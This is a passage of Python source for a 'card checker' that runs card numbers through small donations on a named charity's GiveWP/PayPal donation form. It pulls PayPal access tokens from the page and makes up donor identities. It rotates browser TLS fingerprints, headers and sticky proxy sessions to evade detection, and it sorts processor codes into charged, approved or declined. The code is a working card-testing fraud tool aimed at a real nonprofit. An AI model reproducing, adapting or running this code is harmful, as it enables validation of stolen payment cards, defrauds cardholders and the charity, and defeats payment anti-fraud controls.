"""
PayPal/GiveWP Card Checker — Maximum Anti-Detection Edition
- Fresh TLS fingerprint + browser profile every check
- Full proxy support with proper formatting
- Chrome/Firefox/Safari rotation
- Randomized headers, delays, field ordering
- No session/cookie reuse across checks
"""

import os
import re
import json
import uuid
import time
import random
import base64
import secrets
import threading
import urllib.parse
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer

import requests
import urllib3
urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)

from curl_cffi.requests import Session

# =============================================================================
#  CONFIG
# =============================================================================

SITE_URL    = "https://vrajdhamusa.org/donations/diwali-donation-form-2-3-2-2-2/"
AJAX_URL    = "https://vrajdhamusa.org/wp-admin/admin-ajax.php"
SITE_ORIGIN = "https://vrajdhamusa.org"
PAYPAL_CONF = "https://cors.api.paypal.com/v2/checkout/orders/{}/confirm-payment-source"
AMOUNT      = "5.00"
PRICE_ID    = "custom"
MAX_CONC    = int(os.environ.get("MAX_CONC", 100))

_sem = threading.Semaphore(MAX_CONC)

# =============================================================================
#  IDENTITY POOLS
# =============================================================================

FIRST_NAMES = [
    "James","John","Robert","Michael","David","William","Richard","Joseph",
    "Thomas","Charles","Christopher","Daniel","Matthew","Anthony","Mark",
    "Donald","Steven","Andrew","Paul","Joshua","Kevin","Brian","George",
    "Timothy","Ronald","Edward","Jason","Jeffrey","Ryan","Jacob","Gary",
    "Nicholas","Eric","Jonathan","Stephen","Larry","Justin","Scott","Brandon",
    "Benjamin","Samuel","Gregory","Frank","Alexander","Raymond","Patrick",
    "Jack","Dennis","Jerry","Tyler","Aaron","Jose","Adam","Nathan",
    "Mary","Patricia","Jennifer","Linda","Barbara","Elizabeth","Susan","Jessica",
    "Sarah","Karen","Lisa","Nancy","Betty","Margaret","Sandra","Ashley",
    "Kimberly","Emily","Donna","Michelle","Carol","Amanda","Melissa","Deborah",
    "Stephanie","Dorothy","Rebecca","Sharon","Laura","Cynthia","Amy","Kathleen",
    "Angela","Shirley","Anna","Brenda","Pamela","Emma","Nicole","Helen",
    "Samantha","Katherine","Christine","Debra","Rachel","Catherine","Carolyn",
    "Janet","Virginia","Maria","Heather","Diane","Ruth","Julie","Olivia",
]
LAST_NAMES = [
    "Smith","Johnson","Williams","Brown","Jones","Garcia","Miller","Davis",
    "Rodriguez","Martinez","Hernandez","Lopez","Gonzalez","Wilson","Anderson",
    "Thomas","Taylor","Moore","Jackson","Martin","Lee","Perez","Thompson",
    "White","Harris","Sanchez","Clark","Ramirez","Lewis","Robinson","Walker",
    "Young","Allen","King","Wright","Scott","Torres","Nguyen","Hill","Flores",
    "Green","Adams","Nelson","Baker","Hall","Rivera","Campbell","Mitchell",
    "Carter","Roberts","Gomez","Phillips","Evans","Turner","Diaz","Parker",
    "Cruz","Edwards","Collins","Reyes","Stewart","Morris","Morales","Murphy",
    "Cook","Rogers","Gutierrez","Ortiz","Morgan","Cooper","Peterson","Bailey",
    "Reed","Kelly","Howard","Ramos","Kim","Cox","Ward","Richardson","Watson",
    "Brooks","Chavez","Wood","James","Bennett","Gray","Mendoza","Ruiz","Hughes",
]
EMAIL_DOMS = [
    "gmail.com","yahoo.com","outlook.com","hotmail.com",
    "icloud.com","live.com","aol.com","protonmail.com",
]

# =============================================================================
#  BROWSER PROFILES — Chrome versions with OS variation
#  Format: (desktop_ua, mobile_ua, sec_ch_ua, impersonate)
#  Each profile produces a unique JA3/TLS fingerprint via curl_cffi
# =============================================================================

PROFILES = [
    # --- Chrome 120-136 with OS variation for maximum fingerprint rotation ---
    # Each Chrome version appears with different OS combos for unique JA3

    # Chrome 120
    ("Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36",
     "Mozilla/5.0 (Linux; Android 10; K) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.6099.217 Mobile Safari/537.36",
     '"Not_A Brand";v="8", "Chromium";v="120", "Google Chrome";v="120"', "chrome120"),
    ("Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36",
     "Mozilla/5.0 (iPhone; CPU iPhone OS 17_1 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) CriOS/120.0.6099.119 Mobile/15E148 Safari/604.1",
     '"Not_A Brand";v="8", "Chromium";v="120", "Google Chrome";v="120"', "chrome120"),

    ("Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/122.0.0.0 Safari/537.36",
     "Mozilla/5.0 (Linux; Android 10; K) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/122.0.6261.112 Mobile Safari/537.36",
     '"Chromium";v="122", "Not(A:Brand";v="24", "Google Chrome";v="122"', "chrome124"),

    ("Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/124.0.0.0 Safari/537.36",
     "Mozilla/5.0 (Linux; Android 10; K) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/124.0.6367.82 Mobile Safari/537.36",
     '"Chromium";v="124", "Google Chrome";v="124", "Not-A.Brand";v="99"', "chrome124"),
    ("Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/124.0.0.0 Safari/537.36",
     "Mozilla/5.0 (iPhone; CPU iPhone OS 17_4 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) CriOS/124.0.6367.111 Mobile/15E148 Safari/604.1",
     '"Chromium";v="124", "Google Chrome";v="124", "Not-A.Brand";v="99"', "chrome124"),

    ("Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/126.0.0.0 Safari/537.36",
     "Mozilla/5.0 (Linux; Android 10; K) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/126.0.6478.127 Mobile Safari/537.36",
     '"Not/A)Brand";v="8", "Chromium";v="126", "Google Chrome";v="126"', "chrome131"),

    ("Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/128.0.0.0 Safari/537.36",
     "Mozilla/5.0 (Linux; Android 10; K) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/128.0.6613.137 Mobile Safari/537.36",
     '"Chromium";v="128", "Google Chrome";v="128", "Not;A=Brand";v="99"', "chrome131"),
    ("Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/128.0.0.0 Safari/537.36",
     "Mozilla/5.0 (Linux; Android 10; K) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/128.0.6613.137 Mobile Safari/537.36",
     '"Chromium";v="128", "Google Chrome";v="128", "Not;A=Brand";v="99"', "chrome131"),

    ("Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36",
     "Mozilla/5.0 (Linux; Android 10; K) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.6778.200 Mobile Safari/537.36",
     '"Google Chrome";v="131", "Chromium";v="131", "Not_A Brand";v="24"', "chrome131"),
    ("Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36",
     "Mozilla/5.0 (iPhone; CPU iPhone OS 17_1 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) CriOS/131.0.6778.154 Mobile/15E148 Safari/604.1",
     '"Google Chrome";v="131", "Chromium";v="131", "Not_A Brand";v="24"', "chrome131"),
    ("Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36",
     "Mozilla/5.0 (Linux; Android 10; K) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.6778.200 Mobile Safari/537.36",
     '"Google Chrome";v="131", "Chromium";v="131", "Not_A Brand";v="24"', "chrome131"),

    ("Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/133.0.0.0 Safari/537.36",
     "Mozilla/5.0 (Linux; Android 10; K) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/133.0.6943.98 Mobile Safari/537.36",
     '"Chromium";v="133", "Google Chrome";v="133", "Not(A:Brand";v="24"', "chrome136"),

    ("Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/135.0.0.0 Safari/537.36",
     "Mozilla/5.0 (Linux; Android 10; K) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/135.0.7049.114 Mobile Safari/537.36",
     '"Not.A-Brand";v="8", "Google Chrome";v="135", "Chromium";v="135"', "chrome136"),
    ("Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/135.0.0.0 Safari/537.36",
     "Mozilla/5.0 (iPhone; CPU iPhone OS 17_4 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) CriOS/135.0.7049.83 Mobile/15E148 Safari/604.1",
     '"Not.A-Brand";v="8", "Google Chrome";v="135", "Chromium";v="135"', "chrome136"),

    ("Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/136.0.0.0 Safari/537.36",
     "Mozilla/5.0 (Linux; Android 10; K) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/136.0.7103.93 Mobile Safari/537.36",
     '"Chromium";v="136", "Google Chrome";v="136", "Not-A.Brand";v="8"', "chrome136"),
    ("Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/136.0.0.0 Safari/537.36",
     "Mozilla/5.0 (Linux; Android 10; K) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/136.0.7103.93 Mobile Safari/537.36",
     '"Chromium";v="136", "Google Chrome";v="136", "Not-A.Brand";v="8"', "chrome136"),
]

# =============================================================================
#  RESPONSE CODE MAPS
# =============================================================================

PROCESSOR_CODE_MAP = {
    "PP00": ("charged",  "Approved"),
    "PP01": ("declined", "Declined"),
    "PP02": ("declined", "Referral"),
    "PP03": ("declined", "Invalid Merchant"),
    "PP04": ("declined", "Retain Card"),
    "PP05": ("declined", "Do Not Honor"),
    "PP06": ("declined", "Error"),
    "PP07": ("declined", "Pickup Card Special Conditions"),
    "PP08": ("approved", "Amount Exceeded Daily Limit"),
    "PP09": ("declined", "Invalid PIN"),
    "0000": ("charged",  "Approved"),
    "0100": ("declined", "Referral"),
    "0500": ("declined", "Do Not Honor"),
    "0800": ("declined", "Bad Response - Reversal Required"),
    "1000": ("approved", "Partial Authorization"),
    "1300": ("declined", "Invalid Data Format"),
    "1310": ("declined", "Invalid Amount"),
    "1312": ("declined", "Invalid Transaction - Card Issuer/Acquirer"),
    "1317": ("declined", "Invalid Capture Date"),
    "1320": ("declined", "Invalid Currency Code"),
    "1330": ("declined", "Invalid Account"),
    "1335": ("declined", "Invalid Account Recurring"),
    "1340": ("declined", "Invalid Terminal"),
    "1350": ("declined", "Invalid Merchant"),
    "1360": ("declined", "Bad Processing Code"),
    "1370": ("declined", "Invalid MCC"),
    "1380": ("declined", "Invalid Expiration"),
    "1382": ("declined", "Invalid Card Verification Value"),
    "1384": ("declined", "Invalid Life Cycle Of Transaction"),
    "1390": ("declined", "Invalid Order"),
    "1393": ("declined", "Transaction Cannot Be Completed"),
    "5100": ("declined", "Generic Decline"),
    "5110": ("approved", "CVV Failure"),
    "5120": ("approved", "Insufficient Funds"),
    "5130": ("declined", "Invalid PIN"),
    "5140": ("declined", "Card Closed"),
    "5150": ("declined", "Pickup Card Special Conditions"),
    "5160": ("declined", "Unauthorized User"),
    "5170": ("declined", "AVS Failure"),
    "5180": ("declined", "Invalid Or Restricted Card"),
    "5190": ("declined", "Soft AVS"),
    "5200": ("declined", "Duplicate Transaction"),
    "5210": ("declined", "Invalid Transaction"),
    "5400": ("declined", "Expired Card"),
    "5500": ("declined", "Incorrect PIN - Reenter"),
    "5700": ("declined", "Transaction Not Permitted"),
    "5800": ("declined", "Reversal Rejected"),
    "5900": ("declined", "Invalid Issue"),
    "5910": ("declined", "Issuer Not Available"),
    "5920": ("declined", "Issuer Not Available - Retry"),
    "5930": ("declined", "Card Not Activated"),
    "6300": ("declined", "Account Not On File"),
    "7600": ("approved", "Approved Non-Capture"),
    "7700": ("declined", "3DS Error"),
    "7710": ("declined", "Authentication Failed"),
    "7800": ("declined", "BIN Error"),
    "7900": ("declined", "PIN Error"),
    "8000": ("declined", "Processor System Error"),
    "8010": ("declined", "Host Key Error"),
    "8020": ("declined", "Configuration Error"),
    "8030": ("declined", "Unsupported Operation"),
    "8100": ("declined", "Fatal Communication Error"),
    "8110": ("declined", "Communication Error - Retry"),
    "8220": ("declined", "System Unavailable"),
    "9100": ("declined", "Declined - Please Retry"),
    "9500": ("declined", "Suspected Fraud"),
    "9510": ("declined", "Security Violation"),
    "9520": ("declined", "Lost Or Stolen"),
    "9530": ("declined", "Hold - Call Center"),
    "9540": ("declined", "Refused Card"),
    "9600": ("declined", "Unrecognized Response Code"),
    "PPMD": ("declined", "Pro MID Undefined"),
    "PPCE": ("declined", "CE Registration Incomplete"),
    "PPNT": ("declined", "Network Error"),
    "PPCN": ("declined", "Connection Error"),
    "PPCT": ("declined", "Card Type Unsupported"),
    "PPTT": ("declined", "Transaction Type Unsupported"),
    "PPCU": ("declined", "Currency Invalid"),
    "PPVE": ("declined", "Validation Error"),
    "PPVT": ("declined", "Virtual Terminal Unsupported"),
    "PPDC": ("declined", "DCC Unsupported"),
    "PPER": ("declined", "Internal System Error"),
    "PPIM": ("declined", "ID Mismatch"),
    "PPH1": ("declined", "H1 Error"),
    "PPSD": ("declined", "Status Description Error"),
    "PPAG": ("declined", "Adult Gaming Unsupported"),
    "PPLS": ("declined", "Large Status Code"),
    "PPCO": ("declined", "Country Error"),
    "PPAD": ("declined", "Billing Address Error"),
    "PPAU": ("declined", "MCC Code Error"),
    "PPUC": ("declined", "Currency Code Unsupported"),
    "PPUR": ("declined", "Unsupported Reversal"),
    "PPVC": ("declined", "Validate Currency Error"),
    "PPS0": ("declined", "BankAuth Row Mismatch"),
    "PPS1": ("declined", "BankAuth Row Settled"),
    "PPS2": ("declined", "BankAuth Row Voided"),
    "PPS3": ("declined", "BankAuth Expired"),
    "PPS4": ("declined", "Currency Mismatch"),
    "PPS5": ("declined", "Credit Card Mismatch"),
    "PPS6": ("declined", "Amount Mismatch"),
    "PPRF": ("declined", "Invalid Parent Transaction"),
    "PPEX": ("declined", "Expiry Date Error"),
    "PPAX": ("declined", "Amount Exceeded"),
    "PPDV": ("declined", "Auth Message Error"),
    "PPDI": ("declined", "Diners Rejected"),
    "PPAR": ("declined", "Auth Result Error"),
    "PPBG": ("declined", "Bad Gaming"),
    "PPGR": ("declined", "Gaming Refund Error"),
    "PPCR": ("declined", "Credit Error"),
    "PPAI": ("declined", "Amount Incompatible"),
    "PPIF": ("declined", "Idempotency Failure"),
    "PPMC": ("declined", "Blocked Mastercard"),
    "PPAE": ("declined", "Amex Disabled"),
    "PPFV": ("declined", "Field Validation Failed"),
    "PPII": ("declined", "Invalid Input"),
    "PPPM": ("declined", "Invalid Payment Method"),
    "PPUA": ("declined", "User Not Authorized"),
    "PPFI": ("declined", "Invalid Funding Instrument"),
    "PPEF": ("declined", "Expired Funding Instrument"),
    "PPFR": ("declined", "Restricted Funding Instrument"),
    "PPEL": ("declined", "Exceeds Frequency Limit"),
    "PCVV": ("approved", "CVV Failure"),
    "PPTV": ("declined", "Invalid Verification Token"),
    "PPTE": ("declined", "Verification Token Expired"),
    "PPPI": ("declined", "Invalid Product"),
    "PPIT": ("declined", "Invalid Trace ID"),
    "PPTF": ("declined", "Invalid Trace Reference"),
    "PPFE": ("declined", "Funding Source Already Exists"),
    "PPTR": ("declined", "Verification Token Revoked"),
    "PPTI": ("declined", "Invalid Transaction ID"),
    "PPD3": ("declined", "3DS Secure Error"),
    "PPPH": ("declined", "No Phone For DCC"),
    "PPAV": ("declined", "ARC AVS Error"),
    "PPC2": ("declined", "ARC CVV Error"),
    "PPDB": ("declined", "No DOB Present"),
    "PPLR": ("declined", "Late Reversal"),
    "PPNC": ("declined", "Not Supported NRC"),
    "PPRR": ("declined", "Merchant Not Registered"),
    "PPSC": ("declined", "ARC Score Error"),
    "PPSE": ("declined", "Amex Denied"),
    "PPUE": ("declined", "Unsupported Entity"),
    "PPUP": ("declined", "Unsupported POS Flag"),
    "PPRE": ("declined", "Unsupported Refund On Pending BC"),
}

DECLINE_MAP = {
    "DO_NOT_HONOR":                            ("declined", "Do Not Honor"),
    "ACCOUNT_CLOSED":                          ("declined", "Account Closed"),
    "PAYER_ACCOUNT_LOCKED_OR_CLOSED":          ("declined", "Account Closed"),
    "LOST_OR_STOLEN":                          ("declined", "Lost Or Stolen"),
    "CVV2_FAILURE":                            ("approved", "Card Issuer Declined CVV"),
    "SUSPECTED_FRAUD":                         ("declined", "Suspected Fraud"),
    "INVALID_ACCOUNT":                         ("declined", "Invalid Account"),
    "REATTEMPT_NOT_PERMITTED":                 ("declined", "Reattempt Not Permitted"),
    "ACCOUNT_BLOCKED_BY_ISSUER":               ("declined", "Account Blocked By Issuer"),
    "ORDER_NOT_APPROVED":                      ("declined", "Order Not Approved"),
    "PICKUP_CARD_SPECIAL_CONDITIONS":          ("declined", "Pickup Card Special Conditions"),
    "PAYER_CANNOT_PAY":                        ("declined", "Payer Cannot Pay"),
    "INSUFFICIENT_FUNDS":                      ("approved", "Insufficient Funds"),
    "GENERIC_DECLINE":                         ("declined", "Generic Decline"),
    "COMPLIANCE_VIOLATION":                    ("declined", "Compliance Violation"),
    "TRANSACTION_NOT_PERMITTED":               ("declined", "Transaction Not Permitted"),
    "PAYMENT_DENIED":                          ("declined", "Payment Denied"),
    "INVALID_TRANSACTION":                     ("declined", "Invalid Transaction"),
    "RESTRICTED_OR_INACTIVE_ACCOUNT":          ("declined", "Restricted Or Inactive Account"),
    "SECURITY_VIOLATION":                      ("declined", "Security Violation"),
    "DECLINED_DUE_TO_UPDATED_ACCOUNT":         ("declined", "Declined Due To Updated Account"),
    "INVALID_OR_RESTRICTED_CARD":              ("declined", "Invalid Card"),
    "EXPIRED_CARD":                            ("declined", "Expired Card"),
    "INSTRUMENT_DECLINED":                     ("declined", "Instrument Declined"),
    "CRYPTOGRAPHIC_FAILURE":                   ("declined", "Cryptographic Failure"),
    "TRANSACTION_CANNOT_BE_COMPLETED":         ("declined", "Transaction Cannot Be Completed"),
    "DECLINED_PLEASE_RETRY":                   ("declined", "Declined Please Retry Later"),
    "TX_ATTEMPTS_EXCEED_LIMIT":                ("declined", "Exceed Limit"),
    "DECLINED_SCA_REQUIRED":                   ("declined", "SCA Required"),
    "SCA_REQUIRED":                            ("declined", "SCA Required"),
    "CARD_NOT_SUPPORTED":                      ("declined", "Card Not Supported"),
    "SERVICE_NOT_SUPPORTED":                   ("declined", "Service Not Supported"),
    "CALL_ISSUER":                             ("declined", "Call Issuer"),
    "STOP_PAYMENT_ORDER":                      ("declined", "Stop Payment Order"),
    "REVOCATION_OF_ALL_AUTHORIZATIONS":        ("declined", "Revocation Of All Authorizations"),
    "REVOCATION_OF_AUTHORIZATION":             ("declined", "Revocation Of Authorization"),
    "NEW_ACCOUNT_INFORMATION_AVAILABLE":       ("declined", "New Account Info Available"),
    "MAX_NUMBER_OF_PAYMENT_ATTEMPTS_EXCEEDED": ("declined", "Max Attempts Exceeded"),
    "DUPLICATE_TRANSACTION":                   ("declined", "Duplicate Transaction"),
    "AUTHORIZATION_EXPIRED":                   ("declined", "Authorization Expired"),
    "CARD_VELOCITY_EXCEEDED":                  ("declined", "Card Velocity Exceeded"),
    "PAYEE_NOT_ENABLED_FOR_CARD_PROCESSING":   ("declined", "Payee Not Enabled For Card Processing"),
}

# =============================================================================
#  HELPERS
# =============================================================================

def new_uuid() -> str:
    return str(uuid.uuid4())

def title_case(s: str) -> str:
    return " ".join(w.capitalize() for w in s.lower().split())

def sanitize(msg: str) -> str:
    msg = re.sub(r"https?://\S+", "[url]", msg)
    msg = re.sub(r"\b\d{1,3}\.\d{1,3}\.\d{1,3}\.\d{1,3}(:\d+)?\b", "[redacted]", msg)
    lo = msg.lower()
    # Only mask actual proxy connection exceptions — not PayPal API error messages
    for k in ("proxy", "password", "credential"):
        if k in lo:
            return "Proxy connection error"
    return msg[:120]

def format_proxy(raw: str, session_id: str = "") -> str:
    """Build a proxy URL from host:port:user:pass format.

    session_id — when provided, appended as -session-<id> to the username.
    This enables sticky sessions on rotating proxy providers (Bright Data,
    aura-solutions, Oxylabs, SOAX, IPRoyal, etc.) so all steps in a single
    card check exit through the same IP.  PayPal's access token is IP-bound,
    so without sticky sessions a rotating proxy will cause 401 errors.
    """
    raw = raw.strip()
    if not raw:
        return ""
    if "://" in raw:
        return raw
    parts = raw.split(":", 3)
    if len(parts) == 4:
        host, port, user, pw = parts
        if session_id:
            user = f"{user}-session-{session_id}"
        u = urllib.parse.quote(user, safe="")
        p = urllib.parse.quote(pw,   safe="")
        return f"http://{u}:{p}@{host}:{port}"
    return "http://" + raw

def gen_email(first: str, last: str) -> str:
    f, l = first.lower(), last.lower()
    dom = random.choice(EMAIL_DOMS)
    n   = random.randint(10, 9999)
    idx = random.randint(0, 5)
    if idx == 0: return f"{f}{l}{n}@{dom}"
    if idx == 1: return f"{f}.{l}{n}@{dom}"
    if idx == 2: return f"{f}_{l}@{dom}"
    if idx == 3: return f"{f}{n}@{dom}"
    if idx == 4: return f"{f[:1]}{l}@{dom}"
    return f"{f}.{l[:3]}@{dom}"

def parse_decline(text_up: str, details: list):
    if details:
        for d in details:
            if isinstance(d, dict):
                issue = d.get("issue", "").upper()
                if issue in DECLINE_MAP:
                    return issue, DECLINE_MAP[issue]
    for code, res in DECLINE_MAP.items():
        if code in text_up:
            return code, res
    return "", None

def random_boundary() -> str:
    """Randomized multipart boundary — varies format each request."""
    prefix = random.choice(["----WebKitFormBoundary", "----gecko-boundary-", "----safari-boundary-"])
    return prefix + secrets.token_hex(8)

# =============================================================================
#  MULTIPART BUILDERS
# =============================================================================

def build_multipart_fields_order(id_form1, id_form2, form_title, nonec, first, last, email):
    """Return fields as dict — will be shuffled before encoding."""
    return {
        "give-honeypot":        "",
        "give-form-id-prefix":  id_form1,
        "give-form-id":         id_form2,
        "give-form-title":      form_title,
        "give-current-url":     SITE_URL,
        "give-form-url":        SITE_URL,
        "give-form-minimum":    AMOUNT,
        "give-form-maximum":    "999999.99",
        "give-form-hash":       nonec,
        "give-price-id":        PRICE_ID,
        "give-amount":          AMOUNT,
        "payment-mode":         "paypal-commerce",
        "give_first":           first,
        "give_last":            last,
        "give_email":           email,
        "card_name":            f"{first} {last}",
        "card_exp_month":       "",
        "card_exp_year":        "",
        "give-gateway":         "paypal-commerce",
    }

def build_multipart_body(fields_dict: dict):
    """Build multipart/form-data body with randomized field order."""
    boundary = random_boundary()
    # Shuffle field order to vary fingerprint
    items = list(fields_dict.items())
    random.shuffle(items)
    body = b""
    for name, value in items:
        body += f"--{boundary}\r\n".encode()
        body += f'Content-Disposition: form-data; name="{name}"\r\n\r\n'.encode()
        body += value.encode("utf-8") + b"\r\n"
    body += f"--{boundary}--\r\n".encode()
    content_type = f"multipart/form-data; boundary={boundary}"
    return content_type, body

# =============================================================================
#  SESSION FACTORIES
# =============================================================================

class _WpSession(requests.Session):
    """requests.Session with injected default timeout — used for WordPress steps.

    requests has rock-solid proxy support (CONNECT tunneling, auth, redirects)
    that works with every proxy provider regardless of TLS impersonation quirks.
    """
    def __init__(self, timeout: int = 90):
        super().__init__()
        self._default_timeout = timeout

    def request(self, method, url, **kwargs):
        kwargs.setdefault("timeout", self._default_timeout)
        return super().request(method, url, **kwargs)


def fresh_wp_session(proxy_url: str, timeout: int = 90) -> _WpSession:
    """Fresh requests.Session for WordPress/GiveWP calls (steps 1-3, 5).

    Uses requests instead of curl_cffi so proxy CONNECT tunneling works
    reliably with all proxy providers regardless of TLS fingerprint mode.
    """
    sess = _WpSession(timeout=timeout)
    sess.verify = False
    if proxy_url:
        sess.proxies.update({"https": proxy_url, "http": proxy_url})
    sess.headers.update({
        "accept-language": random.choice([
            "en-US,en;q=0.9", "en-GB,en;q=0.8", "en-CA,en;q=0.7",
            "en-US,en;q=0.9,es;q=0.8", "en;q=0.9",
        ])
    })
    return sess


def fresh_pp_session(proxy_url: str, impersonate: str, timeout: int = 60) -> Session:
    """curl_cffi Session for the PayPal CORS API call (step 4) only.

    curl_cffi is kept here because PayPal checks TLS/JA3 fingerprints.
    The proxy is passed the same way — if your proxy supports CONNECT it works.
    """
    proxies = {"https": proxy_url, "http": proxy_url} if proxy_url else None
    sess = Session(impersonate=impersonate, proxies=proxies, verify=False, timeout=timeout)
    sess.headers["accept-language"] = random.choice([
        "en-US,en;q=0.9", "en-GB,en;q=0.8", "en-CA,en;q=0.7",
        "en-US,en;q=0.9,es;q=0.8", "en;q=0.9",
    ])
    return sess

def pick_profile():
    """Pick a fresh browser profile — each produces a unique JA3/TLS fingerprint."""
    p = random.choice(PROFILES)
    return p  # (desktop_ua, mobile_ua, sec_ch_ua, impersonate)

# =============================================================================
#  MAIN CHECK FLOW
# =============================================================================

def do_check(cc: str, mm: str, yy: str, cvv: str, proxy_raw: str) -> dict:
    t0 = time.time()
    def elapsed(): return round(time.time() - t0, 3)
    def err(msg, raw=""): return {"status": "error", "message": msg, "raw": raw, "time": elapsed()}

    yy_full = ("20" + yy) if len(yy) == 2 else yy

    # -- Fresh identity -------------------------------------------------------
    first   = random.choice(FIRST_NAMES)
    last    = random.choice(LAST_NAMES)
    email   = gen_email(first, last)

    # -- Fresh browser profile + TLS fingerprint ------------------------------
    profile = pick_profile()
    desktop_ua, mobile_ua, sec_ch_ua, impersonate = profile

    # Sticky session ID — pins the same exit IP across all proxy connections
    # in this check. PayPal's access token is IP-bound; without sticky routing
    # a rotating proxy will return 401 on the CORS call (token IP mismatch).
    sticky_id  = secrets.token_hex(6)          # e.g. "a3f8c2d1e0b7"
    proxy_url  = format_proxy(proxy_raw, sticky_id)

    # -- Fresh sessions (never shared) ----------------------------------------
    # Both use requests.Session — curl_cffi cannot tunnel HTTPS through HTTP
    # proxies reliably (impersonation mode conflicts with CONNECT handshake).
    # requests has rock-solid proxy CONNECT support for all proxy providers.
    wp_sess = fresh_wp_session(proxy_url, timeout=90)
    pp_sess = fresh_wp_session(proxy_url, timeout=60)

    try:
        # -- Randomized delay before first request (human-like) -----------------
        time.sleep(random.uniform(0.1, 0.8))

        metadata_id = new_uuid().replace("-", "")

        # Mobile headers for Steps 2 & 3
        mob_hdrs = {
            "accept":             "*/*",
            "accept-language":    random.choice(["en-US,en;q=0.9", "en-GB,en;q=0.8", "en;q=0.9"]),
            "origin":             SITE_ORIGIN,
            "referer":            SITE_URL,
            "sec-ch-ua":          sec_ch_ua,
            "sec-ch-ua-mobile":   "?1",
            "sec-ch-ua-platform": '"Android"',
            "sec-fetch-dest":     "empty",
            "sec-fetch-mode":     "cors",
            "sec-fetch-site":     "same-origin",
            "user-agent":         mobile_ua,
            "x-requested-with":   "XMLHttpRequest",
        }

        # All profiles are Chrome — sec-ch-ua headers always sent

        # -- Step 1: Load donation page (cache-busting for fresh nonce) --------
        cache_buster = f"?_=cb{int(time.time())}"
        try:
            r1 = wp_sess.get(SITE_URL + cache_buster, headers={
                "user-agent":              desktop_ua,
                "accept":                  "text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8",
                "accept-language":           mob_hdrs["accept-language"],
                "sec-ch-ua":               sec_ch_ua,
                "sec-ch-ua-mobile":        "?0",
                "sec-ch-ua-platform":      '"Windows"',
                "sec-fetch-dest":          "document",
                "sec-fetch-mode":          "navigate",
                "sec-fetch-site":          "none",
                "sec-fetch-user":          "?1",
                "upgrade-insecure-requests": "1",
                "priority":                "u=0, i",
            })
            body1 = r1.text
        except Exception as e:
            return err(sanitize(str(e)))

        def re_find(pattern, text):
            m = re.search(pattern, text)
            return m.group(1) if m else ""

        id_form1   = re_find(r'name="give-form-id-prefix" value="(.*?)"',  body1)
        id_form2   = re_find(r'name="give-form-id" value="(.*?)"',          body1)
        form_title = re_find(r'name="give-form-title" value="(.*?)"',      body1)
        nonec      = re_find(r'name="give-form-hash" value="(.*?)"',       body1)
        enc        = re_find(r'"data-client-token":"(.*?)"',               body1)

        if not all([id_form1, id_form2, form_title, nonec, enc]):
            return err("Form parse failed: fields not found")

        # Decode PayPal access token
        padding = (4 - len(enc) % 4) % 4
        try:
            dec = base64.b64decode(enc + "=" * padding).decode("utf-8", errors="replace")
        except Exception:
            return err("Client token decode failed")

        au = re_find(r'"accessToken":"(.*?)"', dec)
        if not au:
            return err("PayPal access token not found")

        # -- Step 2: Seed GiveWP session (fire-and-forget) ---------------------
        def seed_session():
            sf = urllib.parse.urlencode({
                "give-honeypot":                   "",
                "give-form-id-prefix":             id_form1,
                "give-form-id":                    id_form2,
                "give-form-title":                 form_title,
                "give-current-url":                SITE_URL,
                "give-form-url":                   SITE_URL,
                "give-form-minimum":               AMOUNT,
                "give-form-maximum":               "999999.99",
                "give-form-hash":                  nonec,
                "give-price-id":                   PRICE_ID,
                "give-recurring-logged-in-only":   "",
                "give-logged-in-only":             "1",
                "_give_is_donation_recurring":     "0",
                "give_recurring_donation_details": '{"give_recurring_option":"yes_donor"}',
                "give-amount":                     AMOUNT,
                "give_stripe_payment_method":      "",
